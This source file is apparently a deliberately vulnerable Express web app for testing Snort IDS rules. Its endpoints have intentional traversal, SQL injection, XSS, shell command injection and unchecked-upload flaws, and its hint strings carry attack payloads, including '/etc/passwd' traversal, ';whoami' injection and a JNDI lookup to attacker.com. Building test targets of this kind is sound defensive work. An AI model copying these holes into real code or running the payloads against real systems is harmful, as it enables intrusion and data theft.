const express = require('express');
const multer = require('multer');
const path = require('path');
const { exec } = require('child_process');
const fs = require('fs');

const app = express();
const PORT = 80;

// Middleware
app.use(express.json());
app.use(express.urlencoded({ extended: true }));
app.use(express.static(path.join(__dirname, 'public')));

// Multer config for file upload (VULNERABLE - no file type validation)
const storage = multer.diskStorage({
    destination: (req, file, cb) => {
        const uploadDir = path.join(__dirname, 'uploads');
        if (!fs.existsSync(uploadDir)) fs.mkdirSync(uploadDir, { recursive: true });
        cb(null, uploadDir);
    },
    filename: (req, file, cb) => {
        cb(null, file.originalname); // VULNERABLE: keeps original filename
    }
});
const upload = multer({ storage });

// ============================================
// VULNERABLE ENDPOINTS
// ============================================

// --- SID 1000012: Directory Traversal ---
app.get('/api/file', (req, res) => {
    const filename = req.query.name; // VULNERABLE: no path sanitization
    if (!filename) return res.json({ error: 'Missing filename parameter', hint: 'Try: /api/file?name=../../../etc/passwd' });

    const filepath = path.join(__dirname, 'public', filename);
    try {
        if (fs.existsSync(filepath)) {
            const content = fs.readFileSync(filepath, 'utf-8');
            res.json({ success: true, filename, content });
        } else {
            res.json({ success: false, message: `File not found: ${filename}`, path_attempted: filepath });
        }
    } catch (err) {
        res.json({ success: false, error: err.message });
    }
});

// --- SID 1000013: Brute Force Login ---
// --- SID 1000047: Cleartext Password over HTTP ---
app.post('/login', (req, res) => {
    const { username, password } = req.body;
    // VULNERABLE: No rate limiting, no HTTPS, cleartext password
    if (username === 'admin' && password === 'password123') {
        res.json({ success: true, message: 'Login successful!', token: 'fake-jwt-token-12345' });
    } else {
        res.json({ success: false, message: `Login failed for user: ${username}` });
    }
});

// --- SID 1000014-1000017: SQL Injection ---
app.get('/api/search', (req, res) => {
    const query = req.query.q; // VULNERABLE: directly used in "SQL query"
    if (!query) return res.json({ hint: "Try: /api/search?q=' UNION SELECT * FROM users--" });

    // Simulate SQL query (not actually connecting to a DB)
    const fakeSQL = `SELECT * FROM products WHERE name LIKE '%${query}%'`;
    res.json({
        success: true,
        query_executed: fakeSQL,
        message: `Search results for: ${query}`,
        results: [
            { id: 1, name: 'Product A', price: 29.99 },
            { id: 2, name: 'Product B', price: 49.99 }
        ]
    });
});

app.post('/api/search', (req, res) => {
    const { query } = req.body; // VULNERABLE: SQL injection in POST body
    const fakeSQL = `SELECT * FROM products WHERE name LIKE '%${query}%'`;
    res.json({
        success: true,
        query_executed: fakeSQL,
        message: `Search results for: ${query}`,
        results: [
            { id: 1, name: 'Product A', price: 29.99 }
        ]
    });
});

// --- SID 1000018-1000020: XSS ---
app.get('/api/reflect', (req, res) => {
    const input = req.query.input; // VULNERABLE: reflected XSS
    if (!input) return res.json({ hint: 'Try: /api/reflect?input=<script>alert(1)</script>' });

    // Return HTML with unsanitized input (VULNERABLE)
    res.send(`
        <html>
        <head><title>Search Results</title></head>
        <body style="background:#1a1a2e;color:#eee;font-family:monospace;padding:40px;">
            <h2>Search Results</h2>
            <p>You searched for: ${input}</p>
            <p style="color:#ff6b6b;">⚠️ This page is intentionally vulnerable to XSS</p>
        </body>
        </html>
    `);
});

app.post('/api/comment', (req, res) => {
    const { name, comment } = req.body; // VULNERABLE: stored XSS
    res.json({
        success: true,
        message: 'Comment posted!',
        data: { name, comment, timestamp: new Date().toISOString() }
    });
});

// --- SID 1000021-1000022: Command Injection ---
app.get('/api/ping', (req, res) => {
    const host = req.query.host; // VULNERABLE: command injection
    if (!host) return res.json({ hint: 'Try: /api/ping?host=127.0.0.1;whoami' });

    // VULNERABLE: unsanitized input passed to shell
    const cmd = process.platform === 'win32' ? `ping -n 2 ${host}` : `ping -c 2 ${host}`;
    exec(cmd, { timeout: 10000 }, (error, stdout, stderr) => {
        res.json({
            success: !error,
            command_executed: cmd,
            output: stdout || stderr || (error ? error.message : ''),
            warning: 'VULNERABLE: Input is passed directly to shell command'
        });
    });
});

app.get('/api/dns', (req, res) => {
    const domain = req.query.domain; // VULNERABLE: command injection
    if (!domain) return res.json({ hint: 'Try: /api/dns?domain=google.com|whoami' });

    const cmd = process.platform === 'win32' ? `nslookup ${domain}` : `dig ${domain}`;
    exec(cmd, { timeout: 10000 }, (error, stdout, stderr) => {
        res.json({
            success: !error,
            command_executed: cmd,
            output: stdout || stderr || (error ? error.message : '')
        });
    });
});

// --- SID 1000023: Shellshock ---
app.get('/cgi-bin/vulnerable', (req, res) => {
    // Log the User-Agent to simulate CGI behavior (VULNERABLE to Shellshock)
    const userAgent = req.headers['user-agent'] || '';
    res.json({
        success: true,
        message: 'CGI script executed',
        user_agent_received: userAgent,
        server_info: {
            platform: process.platform,
            arch: process.arch,
            node_version: process.version
        }
    });
});

// --- SID 1000024: Log4Shell ---
app.get('/api/log', (req, res) => {
    const username = req.query.username; // VULNERABLE: logged without sanitization
    if (!username) return res.json({ hint: 'Try: /api/log?username=${jndi:ldap://attacker.com/exploit}' });

    // Simulate logging the input (VULNERABLE to Log4Shell-style JNDI injection)
    console.log(`[LOG] User login attempt: ${username}`);
    res.json({
        success: true,
        message: `Logged activity for user: ${username}`,
        logged_value: username,
        warning: 'VULNERABLE: Input logged without sanitization (Log4Shell vector)'
    });
});

// --- SID 1000025: XXE ---
app.post('/api/xml', (req, res) => {
    // Accept raw XML body (VULNERABLE: no XXE prevention)
    let body = '';
    req.on('data', chunk => { body += chunk.toString(); });
    req.on('end', () => {
        res.json({
            success: true,
            message: 'XML processed',
            xml_received: body,
            warning: 'VULNERABLE: XML parsed without disabling external entities'
        });
    });
});

// --- SID 1000026: LDAP Injection ---
// app.get('/api/ldap', (req, res) => {
//     const username = req.query.user; // VULNERABLE: LDAP injection
//     if (!username) return res.json({ hint: 'Try: /api/ldap?user=*)(uid=*))(|(uid=*' });

//     const ldapFilter = `(&(uid=${username})(objectClass=person))`;
//     res.json({
//         success: true,
//         message: 'LDAP search executed',
//         filter_used: ldapFilter,
//         results: [{ dn: `uid=${username},ou=users,dc=example,dc=com`, cn: 'Test User' }],
//         warning: 'VULNERABLE: Input directly interpolated into LDAP filter'
//     });
// });

// --- SID 1000027: Malicious File Upload ---
app.post('/api/upload', upload.single('file'), (req, res) => {
    if (!req.file) return res.json({ error: 'No file uploaded' });

    res.json({
        success: true,
        message: 'File uploaded successfully',
        file: {
            originalName: req.file.originalname,
            savedAs: req.file.filename,
            size: req.file.size,
            mimetype: req.file.mimetype,
            path: req.file.path
        },
        warning: 'VULNERABLE: No file type validation, no content inspection'
    });
});

// --- SID 1000037: Data Exfiltration (Large POST) ---
app.post('/api/data', (req, res) => {
    const dataSize = JSON.stringify(req.body).length;
    res.json({
        success: true,
        message: 'Data received',
        data_size_bytes: dataSize,
        warning: dataSize > 10000 ? 'ALERT: Large data upload detected!' : 'Normal size'
    });
});

// --- SID 1000048: Credit Card in Traffic ---
app.post('/api/payment', (req, res) => {
    const { card_number, expiry, cvv, amount } = req.body;
    // VULNERABLE: Transmits credit card over HTTP (cleartext)
    res.json({
        success: true,
        message: 'Payment processed',
        transaction: {
            card: card_number,
            amount: amount,
            status: 'approved',
            transaction_id: 'TXN-' + Date.now()
        },
        warning: 'VULNERABLE: Credit card transmitted over HTTP (cleartext)'
    });
});

// --- SID 1000049: SSN in Traffic ---
app.post('/api/profile', (req, res) => {
    const { name, ssn, email } = req.body;
    // VULNERABLE: SSN transmitted in cleartext
    res.json({
        success: true,
        message: 'Profile updated',
        profile: { name, ssn, email },
        warning: 'VULNERABLE: SSN transmitted over HTTP (cleartext)'
    });
});

// --- SID 1000055-1000056: Suspicious User-Agent ---
app.get('/api/check-agent', (req, res) => {
    const ua = req.headers['user-agent'] || 'EMPTY';
    const suspicious = ['Python-urllib', 'Go-http-client', 'Wget', 'libwww-perl'];
    const isSuspicious = suspicious.some(s => ua.includes(s)) || ua === 'EMPTY';

    res.json({
        success: true,
        user_agent: ua,
        is_suspicious: isSuspicious,
        message: isSuspicious ? '⚠️ Suspicious User-Agent detected!' : '✅ Normal User-Agent'
    });
});

// --- SID 1000042: HTTP Flood ---
app.get('/api/status', (req, res) => {
    res.json({ status: 'ok', timestamp: new Date().toISOString() });
});

// --- Catch-all for the SPA ---
app.get('*', (req, res) => {
    res.sendFile(path.join(__dirname, 'public', 'index.html'));
});

// Start server
app.listen(PORT, () => {
    console.log(`\n╔══════════════════════════════════════════════════════╗`);
    console.log(`║  🔓 Snort Rule Tester - Vulnerable Web Application   ║`);
    console.log(`║  ⚠️  FOR EDUCATIONAL PURPOSES ONLY                   ║`);
    console.log(`╠══════════════════════════════════════════════════════╣`);
    console.log(`║  Server running on: http://localhost:${PORT}             ║`);
    console.log(`║  Press Ctrl+C to stop                               ║`);
    console.log(`╚══════════════════════════════════════════════════════╝\n`);
});
